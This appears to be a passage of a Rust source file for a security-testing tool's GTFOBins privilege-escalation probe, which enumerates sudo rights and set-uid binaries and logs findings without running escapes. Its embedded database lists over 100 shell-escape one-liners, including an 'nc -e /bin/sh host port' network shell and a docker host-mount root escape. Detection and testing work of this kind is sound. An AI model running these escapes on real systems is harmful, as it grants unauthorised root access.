// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

// SIGNALBENCH - GTFOBins Privilege Escalation Probe (T1548-GTFOBINS)
// Implements comprehensive GTFOBins detection and sudo permission analysis
//
// This technique probes for privilege escalation vectors by:
// - Detecting 100+ GTFOBins binaries on the system
// - Parsing sudo permissions with 'sudo -l'
// - Cross-referencing to identify exploitable combinations
// - Logging shell escape sequences without execution
//
// ACKNOWLEDGEMENTS:
// - GTFOBins project (https://gtfobins.github.io/) - Shell escape database
// - Traitor by liamg (https://github.com/liamg/traitor) - GTFOBins exploitation patterns
// - LinPEAS by Carlos Polop (https://github.com/peass-ng/PEASS-ng) - Enumeration techniques
//
// Developed by Simon Sigre (simon@gocortex.io)
// Part of the GoCortex.io platform for security testing and validation

use crate::config::TechniqueConfig;
use crate::techniques::{
    AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, SimulationResult, Technique, TechniqueParameter,
};
use async_trait::async_trait;
use log::{debug, info, warn};
use std::collections::{HashMap, HashSet};
use std::path::Path;
use std::process::Stdio;
use std::time::{Duration, Instant};
use crate::utils::bounded::Command;
use crate::utils::run_files::{remove_artifacts, trusted_program, RunLog};

/// Hard timeout for any single GTFOBins per-binary telemetry invocation.
/// Keeps the technique from blocking on TTY-grabbing binaries (vi, vim,
/// nvi, more, man, screen, sftp, ssh, nsenter, ...).
const GTFOBINS_CMD_TIMEOUT: Duration = Duration::from_secs(3);

/// Binaries that are known to grab the TTY or drop into an interactive
/// prompt when invoked without sensible flags. For these we deliberately
/// skip the default `--help` branch so they never inherit a real stdin.
const INTERACTIVE_TTY_BINARIES: &[&str] = &[
    "more", "man", "less", "screen", "sftp", "ssh", "nsenter", "unshare", "chroot", "script",
    "watch", "nano", "pico", "view", "nvim",
];

/// Never started, only reported: `cpan` has no option that just prints.  With
/// `--version` or `--help` and nobody to answer its questions it sets itself up
/// in root's home, and for a user goes to the internet.
const NEVER_STARTED: &[&str] = &["cpan"];

fn never_started(binary_path: &str) -> bool {
    let name = std::path::Path::new(binary_path).file_name().and_then(|n| n.to_str());
    name.is_some_and(|n| NEVER_STARTED.contains(&n))
}

/// Run a child process with all three standard streams nulled and a hard
/// timeout that kills it and what it started. Returns a short outcome string suitable for
/// telemetry logging: `"ok"`, `"non_zero_exit"`, `"timed_out"`,
/// `"spawn_error"` or `"not_started"`.
async fn run_bounded(binary_path: &str, args: &[&str]) -> &'static str {
    if never_started(binary_path) {
        return "not_started";
    }
    // From /: several of these load a file of the current directory when there
    // is one (.gdbinit, .irbrc, a Python module), and it may be /tmp.
    match Command::new(binary_path)
        .args(args)
        .current_dir("/")
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .limit(GTFOBINS_CMD_TIMEOUT)
        .status()
        .await
    {
        Ok(status) if status.success() => "ok",
        Ok(_) => "non_zero_exit",
        Err(e) if e.kind() == std::io::ErrorKind::TimedOut => "timed_out",
        Err(_) => "spawn_error",
    }
}

// =============================================================================
// GTFOBins Database - Shell Escape Sequences
// =============================================================================

/// Represents a GTFOBins entry with shell escape information
#[derive(Debug, Clone)]
#[allow(dead_code)]
pub struct GtfobinsEntry {
    pub binary: &'static str,
    pub escape_method: &'static str,
    pub shell_command: &'static str,
    pub requires_args: bool,
    pub category: &'static str,
}

/// Complete GTFOBins database derived from gtfobins.github.io and Traitor
/// Categories: shell (direct shell), sudo (sudo escape), suid (suid abuse), file_read, file_write
pub fn get_gtfobins_database() -> Vec<GtfobinsEntry> {
    vec![
        // Direct shell spawners
        GtfobinsEntry {
            binary: "ash",
            escape_method: "Direct shell",
            shell_command: "ash",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "bash",
            escape_method: "Direct shell",
            shell_command: "bash",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "busybox",
            escape_method: "Busybox shell",
            shell_command: "busybox sh",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "csh",
            escape_method: "Direct shell",
            shell_command: "csh",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "dash",
            escape_method: "Direct shell",
            shell_command: "dash",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "ksh",
            escape_method: "Direct shell",
            shell_command: "ksh",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "sh",
            escape_method: "Direct shell",
            shell_command: "sh",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "zsh",
            escape_method: "Direct shell",
            shell_command: "zsh",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "tmux",
            escape_method: "Terminal multiplexer",
            shell_command: "tmux",
            requires_args: false,
            category: "shell",
        },
        GtfobinsEntry {
            binary: "screen",
            escape_method: "Terminal multiplexer",
            shell_command: "screen",
            requires_args: false,
            category: "shell",
        },
        // Interactive escape via ! command
        GtfobinsEntry {
            binary: "less",
            escape_method: "Interactive !sh",
            shell_command: "less /dev/null -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "more",
            escape_method: "Interactive !sh",
            shell_command: "more /etc/profile -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "man",
            escape_method: "Interactive !sh",
            shell_command: "man man -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ftp",
            escape_method: "Interactive !sh",
            shell_command: "ftp -> !/bin/sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "sftp",
            escape_method: "Interactive !sh",
            shell_command: "sftp user@host -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "psql",
            escape_method: "Interactive \\!",
            shell_command: "psql -> \\! /bin/sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "mysql",
            escape_method: "System command",
            shell_command: "mysql -e '\\! /bin/sh'",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "sqlite3",
            escape_method: "Shell command",
            shell_command: "sqlite3 /dev/null '.shell /bin/sh'",
            requires_args: true,
            category: "sudo",
        },
        // Vim/editor family
        GtfobinsEntry {
            binary: "vi",
            escape_method: "Editor escape",
            shell_command: "vi -> :set shell=/bin/sh -> :shell",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "vim",
            escape_method: "Editor escape",
            shell_command: "vim -> :set shell=/bin/sh -> :shell",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "vimdiff",
            escape_method: "Editor escape",
            shell_command: "vimdiff -> :set shell=/bin/sh -> :shell",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "rvim",
            escape_method: "Python escape",
            shell_command: "rvim -c ':py import os; os.execl(\"/bin/sh\", \"sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "rview",
            escape_method: "Python escape",
            shell_command: "rview -c ':py import os; os.execl(\"/bin/sh\", \"sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "nano",
            escape_method: "Ctrl+R Ctrl+X",
            shell_command: "nano -> Ctrl+R -> Ctrl+X -> sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "pico",
            escape_method: "Ctrl+R Ctrl+X",
            shell_command: "pico -> Ctrl+R -> Ctrl+X -> sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ed",
            escape_method: "Interactive !sh",
            shell_command: "ed -> !/bin/sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ex",
            escape_method: "Interactive !sh",
            shell_command: "ex -> !/bin/sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "emacs",
            escape_method: "Shell buffer",
            shell_command: "emacs -Q -nw --eval '(term \"/bin/sh\")'",
            requires_args: true,
            category: "sudo",
        },
        // Scripting languages
        GtfobinsEntry {
            binary: "python",
            escape_method: "OS system",
            shell_command: "python -c 'import os; os.system(\"/bin/sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "python2",
            escape_method: "OS system",
            shell_command: "python2 -c 'import os; os.system(\"/bin/sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "python3",
            escape_method: "OS system",
            shell_command: "python3 -c 'import os; os.system(\"/bin/sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "perl",
            escape_method: "Exec",
            shell_command: "perl -e 'exec \"/bin/sh\";'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ruby",
            escape_method: "Exec",
            shell_command: "ruby -e 'exec \"/bin/sh\"'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "irb",
            escape_method: "Exec",
            shell_command: "irb -> exec '/bin/bash'",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "lua",
            escape_method: "OS execute",
            shell_command: "lua -e 'os.execute(\"/bin/sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "php",
            escape_method: "System",
            shell_command: "php -r 'system(\"/bin/sh\");'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "node",
            escape_method: "Child process",
            shell_command:
                "node -e 'require(\"child_process\").spawn(\"/bin/sh\", {stdio: [0, 1, 2]})'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "tclsh",
            escape_method: "Exec",
            shell_command: "tclsh -> exec /bin/sh <@stdin >@stdout 2>@stderr",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "wish",
            escape_method: "Exec",
            shell_command: "wish -> exec /bin/sh <@stdin >@stdout 2>@stderr",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "expect",
            escape_method: "Spawn interact",
            shell_command: "expect -c 'spawn /bin/sh; interact'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ghci",
            escape_method: "System call",
            shell_command: "ghci -> System.Process.callCommand \"/bin/sh\"",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ghc",
            escape_method: "System call",
            shell_command: "ghc -e 'System.Process.callCommand \"/bin/sh\"'",
            requires_args: true,
            category: "sudo",
        },
        // AWK family
        GtfobinsEntry {
            binary: "awk",
            escape_method: "System",
            shell_command: "awk 'BEGIN {system(\"/bin/sh\")}'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "gawk",
            escape_method: "System",
            shell_command: "gawk 'BEGIN {system(\"/bin/sh\")}'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "mawk",
            escape_method: "System",
            shell_command: "mawk 'BEGIN {system(\"/bin/sh\")}'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "nawk",
            escape_method: "System",
            shell_command: "nawk 'BEGIN {system(\"/bin/sh\")}'",
            requires_args: true,
            category: "sudo",
        },
        // Find and exec
        GtfobinsEntry {
            binary: "find",
            escape_method: "Exec",
            shell_command: "find . -exec /bin/sh \\; -quit",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "xargs",
            escape_method: "Shell spawn",
            shell_command: "xargs -a /dev/null sh",
            requires_args: true,
            category: "sudo",
        },
        // Environment wrappers
        GtfobinsEntry {
            binary: "env",
            escape_method: "Shell spawn",
            shell_command: "env /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "nice",
            escape_method: "Shell spawn",
            shell_command: "nice /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "nohup",
            escape_method: "Shell spawn",
            shell_command: "nohup /bin/sh -c 'sh <$(tty) >$(tty) 2>$(tty)'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "time",
            escape_method: "Shell spawn",
            shell_command: "time /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "timeout",
            escape_method: "Shell spawn",
            shell_command: "timeout 7d /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "stdbuf",
            escape_method: "Shell spawn",
            shell_command: "stdbuf -i0 /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ionice",
            escape_method: "Shell spawn",
            shell_command: "ionice /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "taskset",
            escape_method: "Shell spawn",
            shell_command: "taskset 1 /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "setarch",
            escape_method: "Shell spawn",
            shell_command: "setarch x86_64 /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "unshare",
            escape_method: "Shell spawn",
            shell_command: "unshare /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "nsenter",
            escape_method: "Shell spawn",
            shell_command: "nsenter /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "chroot",
            escape_method: "Shell spawn",
            shell_command: "chroot / /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "flock",
            escape_method: "Shell spawn",
            shell_command: "flock -u / /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "logsave",
            escape_method: "Shell spawn",
            shell_command: "logsave /dev/null /bin/sh -i",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "script",
            escape_method: "Shell spawn",
            shell_command: "script -q /dev/null",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "start-stop-daemon",
            escape_method: "Shell spawn",
            shell_command: "start-stop-daemon -n $RANDOM -S -x /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "run-parts",
            escape_method: "Regex match",
            shell_command: "run-parts --new-session --regex '^sh$' /bin",
            requires_args: true,
            category: "sudo",
        },
        // Package managers
        GtfobinsEntry {
            binary: "apt",
            escape_method: "Changelog escape",
            shell_command: "apt changelog apt -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "apt-get",
            escape_method: "Changelog escape",
            shell_command: "apt-get changelog apt -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "dpkg",
            escape_method: "Interactive !sh",
            shell_command: "dpkg -l -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "rpm",
            escape_method: "Lua exec",
            shell_command: "rpm --eval '%{lua:os.execute(\"/bin/sh\")}'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "yum",
            escape_method: "Plugin shell",
            shell_command: "yum -q shell -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "cpan",
            escape_method: "Interactive !sh",
            shell_command: "cpan -> ! exec '/bin/sh'",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "gem",
            escape_method: "Open shell",
            shell_command: "gem open -e '/bin/sh -c /bin/sh' rdoc",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "pip",
            escape_method: "System command",
            shell_command: "pip install . --global-option='--install-scripts=/tmp' --prefix=/tmp",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "bundler",
            escape_method: "Help escape",
            shell_command: "bundler help -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        // Compilers and dev tools
        GtfobinsEntry {
            binary: "gcc",
            escape_method: "Wrapper",
            shell_command: "gcc -wrapper /bin/sh,-s .",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "make",
            escape_method: "Eval shell",
            shell_command: "make -s --eval=$'x:\\n\\t-'/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "gdb",
            escape_method: "Shell command",
            shell_command: "gdb -nx -ex '!sh' -ex quit",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "strace",
            escape_method: "Shell spawn",
            shell_command: "strace -o /dev/null /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ltrace",
            escape_method: "Shell spawn",
            shell_command: "ltrace -b -L /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "valgrind",
            escape_method: "Shell spawn",
            shell_command: "valgrind /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "pdb",
            escape_method: "OS system",
            shell_command: "pdb script.py -> import os; os.system('/bin/sh')",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "byebug",
            escape_method: "System",
            shell_command: "byebug script.rb -> system('/bin/sh')",
            requires_args: true,
            category: "sudo",
        },
        // Network tools
        GtfobinsEntry {
            binary: "nmap",
            escape_method: "NSE script",
            shell_command: "nmap --script=script.nse (os.execute('/bin/sh'))",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ssh",
            escape_method: "ProxyCommand",
            shell_command: "ssh -o ProxyCommand=';sh 0<&2 1>&2' x",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "scp",
            escape_method: "Script",
            shell_command: "scp -S script.sh x y (script runs sh)",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "rsync",
            escape_method: "Script",
            shell_command: "rsync -e 'sh -c \"sh 0<&2 1>&2\"' 127.0.0.1:/dev/null",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "socat",
            escape_method: "Exec",
            shell_command: "socat stdin exec:/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "nc",
            escape_method: "Exec",
            shell_command: "nc -e /bin/sh host port",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "ncat",
            escape_method: "Exec",
            shell_command: "ncat -e /bin/sh host port",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "hping3",
            escape_method: "Interactive",
            shell_command: "hping3 -> /bin/sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "iftop",
            escape_method: "Interactive !sh",
            shell_command: "iftop -> !/bin/sh",
            requires_args: false,
            category: "sudo",
        },
        // Archive tools
        GtfobinsEntry {
            binary: "tar",
            escape_method: "Checkpoint",
            shell_command:
                "tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "zip",
            escape_method: "Test script",
            shell_command: "zip file.zip /etc/hosts -T -TT 'sh #'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "unzip",
            escape_method: "Overwrite",
            shell_command: "unzip -K archive.zip (extracts suid binary)",
            requires_args: true,
            category: "suid",
        },
        GtfobinsEntry {
            binary: "cpio",
            escape_method: "Passthrough",
            shell_command: "cpio -o (can overwrite files with suid)",
            requires_args: true,
            category: "suid",
        },
        // Text processing
        GtfobinsEntry {
            binary: "sed",
            escape_method: "Exec",
            shell_command: "sed -n '1e exec sh 1>&0' /etc/hosts",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "split",
            escape_method: "Filter",
            shell_command: "split --filter=/bin/sh /dev/stdin",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "pic",
            escape_method: "Shell",
            shell_command: "pic -U -> .PS -> sh X sh X",
            requires_args: true,
            category: "sudo",
        },
        // Debuggers
        GtfobinsEntry {
            binary: "crash",
            escape_method: "Interactive !sh",
            shell_command: "crash -h -> !sh",
            requires_args: true,
            category: "sudo",
        },
        // System tools
        GtfobinsEntry {
            binary: "systemctl",
            escape_method: "Pager escape",
            shell_command: "systemctl -> !/bin/sh (via PAGER)",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "journalctl",
            escape_method: "Interactive !sh",
            shell_command: "journalctl -> !/bin/sh",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "dmesg",
            escape_method: "Interactive !sh",
            shell_command: "dmesg -H -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "service",
            escape_method: "Path traversal",
            shell_command: "service ../../../../../bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "busctl",
            escape_method: "Interactive !sh",
            shell_command: "busctl --show-machine -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        // Git
        GtfobinsEntry {
            binary: "git",
            escape_method: "Pager",
            shell_command: "PAGER='sh -c \"exec sh 0<&1\"' git -p help",
            requires_args: true,
            category: "sudo",
        },
        // Docker/container
        GtfobinsEntry {
            binary: "docker",
            escape_method: "Container mount",
            shell_command: "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "kubectl",
            escape_method: "Exec",
            shell_command: "kubectl exec -it pod -- /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        // Misc
        GtfobinsEntry {
            binary: "rlwrap",
            escape_method: "Shell wrap",
            shell_command: "rlwrap /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "watch",
            escape_method: "Shell",
            shell_command: "watch -x sh -c 'reset; exec sh 1>&0 2>&0'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "cpulimit",
            escape_method: "Fork",
            shell_command: "cpulimit -l 100 -f /bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "gimp",
            escape_method: "Python-fu",
            shell_command:
                "gimp -idf --batch-interpreter=python-fu-eval -b 'import os; os.system(\"sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "slsh",
            escape_method: "System",
            shell_command: "slsh -e 'system(\"/bin/sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "jrunscript",
            escape_method: "Exec",
            shell_command: "jrunscript -e 'exec(\"/bin/sh -c $@|sh _ echo sh\")'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "rake",
            escape_method: "Backtick",
            shell_command: "rake -p '`/bin/sh 1>&0`'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "pry",
            escape_method: "System",
            shell_command: "pry -> system('/bin/sh')",
            requires_args: false,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "puppet",
            escape_method: "Apply exec",
            shell_command: "puppet apply -e 'exec { \"/bin/sh\": }'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "mail",
            escape_method: "Exec",
            shell_command: "mail --exec='!/bin/sh'",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "run-mailcap",
            escape_method: "Interactive !sh",
            shell_command: "run-mailcap --action=view /etc/hosts -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "check_by_ssh",
            escape_method: "ProxyCommand",
            shell_command: "check_by_ssh -o 'ProxyCommand /bin/sh -i' -H localhost -C xx",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "cowsay",
            escape_method: "Perl escape",
            shell_command: "cowsay -f script.cow (exec '/bin/sh')",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "cowthink",
            escape_method: "Perl escape",
            shell_command: "cowthink -f script.cow (exec '/bin/sh')",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "gtester",
            escape_method: "Script",
            shell_command: "gtester -q script.sh (#!/bin/sh exec sh)",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "eb",
            escape_method: "Interactive !sh",
            shell_command: "eb logs -> !/bin/sh",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "capsh",
            escape_method: "Shell",
            shell_command: "capsh --",
            requires_args: true,
            category: "sudo",
        },
        GtfobinsEntry {
            binary: "check_cups",
            escape_method: "COBOL escape",
            shell_command: "check_cups with COBOL system call",
            requires_args: true,
            category: "sudo",
        },
        // Capability tools (for SUID exploitation)
        GtfobinsEntry {
            binary: "setcap",
            escape_method: "Set caps",
            shell_command: "setcap cap_setuid+ep /path/to/binary",
            requires_args: true,
            category: "suid",
        },
        GtfobinsEntry {
            binary: "getcap",
            escape_method: "Enumerate",
            shell_command: "getcap -r / 2>/dev/null",
            requires_args: true,
            category: "suid",
        },
    ]
}

/// Represents a detected exploitable binary
#[derive(Debug, Clone)]
#[allow(dead_code)]
pub struct ExploitableBinary {
    pub binary_path: String,
    pub binary_name: String,
    pub sudo_allowed: bool,
    pub suid_set: bool,
    pub escape_method: String,
    pub shell_command: String,
    pub category: String,
}

/// Where the probe looks for the database's programs.
const COMMON_PATHS: [&str; 5] = ["/usr/bin", "/usr/sbin", "/bin", "/sbin", "/usr/local/bin"];

/// Each program of the database found in `dirs`, by its first path there that
/// nobody else can change (`trusted_program`), and a line for each path that
/// somebody can: running that one as root would be running their code, which
/// is why such a directory is dropped from PATH too (`safety::process`).
fn find_binaries(db: &[GtfobinsEntry], dirs: &[&str]) -> (HashMap<String, String>, Vec<String>) {
    let mut found = HashMap::new();
    let mut refused = Vec::new();
    for entry in db {
        for dir in dirs {
            let path = format!("{dir}/{}", entry.binary);
            if !Path::new(&path).exists() {
                continue;
            }
            match trusted_program(Path::new(&path)) {
                Ok(()) => {
                    found.insert(entry.binary.to_string(), path);
                    break;
                }
                Err(why) => refused.push(format!("{path}: {why}, not run")),
            }
        }
    }
    (found, refused)
}

/// The names of the set-uid programs `find` listed, and a line for each that
/// another user can change: its bit says nothing of the program root runs by
/// that name.  A name is only quoted: whoever made the file chose it.
fn suid_names(listed: &str) -> (Vec<String>, Vec<String>) {
    let mut names = Vec::new();
    let mut refused = Vec::new();
    for line in listed.lines() {
        let Some(name) = Path::new(line).file_name() else { continue };
        match trusted_program(Path::new(line)) {
            Ok(()) => names.push(name.to_string_lossy().into_owned()),
            Err(why) => refused.push(format!("{line:?} (set-uid): {}, not run", why.escape_debug())),
        }
    }
    (names, refused)
}

/// What `sudo -l` says the caller may run: every command, or these, by the
/// file name of each.
#[derive(Debug, Default)]
struct SudoRights {
    all: bool,
    named: HashSet<String>,
    denied: HashSet<String>,
}

impl SudoRights {
    /// From the output of `sudo -l`: its lines `(runas) TAG: command, ..`.
    fn parse(listing: &str) -> Self {
        let mut rights = SudoRights::default();
        for line in listing.lines() {
            debug!("[T1548-GTFOBINS] Parsing sudo line: {line}");
            let Some((runas, commands)) = line.trim().strip_prefix('(').and_then(|l| l.split_once(')')) else {
                continue;
            };
            let to_root = runas.split([',', ':', ' ']).any(|r| matches!(r, "ALL" | "root" | "#0"));
            if !to_root && !commands.contains("NOPASSWD:") {
                continue;
            }
            // A comma in a command's arguments is written `\,`
            for command in commands.replace("\\,", " ").split(',') {
                // past the tags (NOPASSWD:, SETENV:) and options (CWD=..)
                let Some(word) = command
                    .split_whitespace()
                    .find(|w| *w == "ALL" || w.starts_with(['/', '!']) || *w == "sudoedit")
                else {
                    continue;
                };
                let name = word.rsplit('/').next().unwrap_or(word).to_string();
                if word == "ALL" {
                    // (ALL, !root) ALL is not all: never as root
                    rights.all |= !runas.contains('!');
                } else if word.starts_with('!') {
                    rights.denied.insert(name);
                } else {
                    rights.named.insert(name);
                }
            }
        }
        rights
    }

    /// Whether a program of the database is one of them; `ALL` stands only
    /// for the programs that are `installed`.
    fn allow(&self, binary: &str, installed: bool) -> bool {
        self.named.contains(binary) || (self.all && installed && !self.denied.contains(binary))
    }
}

// =============================================================================
// T1548-GTFOBINS: GTFOBins Privilege Escalation Probe
// =============================================================================

pub struct GtfobinsProbe {}

#[async_trait]
impl AttackTechnique for GtfobinsProbe {
    fn info(&self) -> Technique {
        Technique {
            id: "T1548-GTFOBINS".to_string(),
            name: "GTFOBins Privilege Escalation Probe".to_string(),
            description: "Comprehensive GTFOBins privilege escalation probe that detects 100+ \
                potentially exploitable binaries on the system. This technique enumerates installed \
                GTFOBins binaries, parses sudo permissions with 'sudo -l', identifies SUID binaries, \
                and cross-references against the GTFOBins database to identify privilege escalation \
                vectors. Generates enumeration telemetry without executing actual shell escapes. \
                Based on the GTFOBins project, Traitor by liamg, and LinPEAS enumeration patterns.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "check_sudo".to_string(),
                    description: "Parse sudo permissions with 'sudo -l'".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "check_suid".to_string(),
                    description: "Scan for SUID binaries in common paths".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "generate_telemetry".to_string(),
                    description: "Execute safe version commands to generate telemetry".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for rapid 'which' command execution, 'sudo -l' enumeration, \
                SUID binary discovery (find -perm), and sequential probing of known GTFOBins. \
                EDR systems will detect: privilege escalation reconnaissance, sudo permission \
                enumeration, SUID/capability scanning, and potential shell escape attempts.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

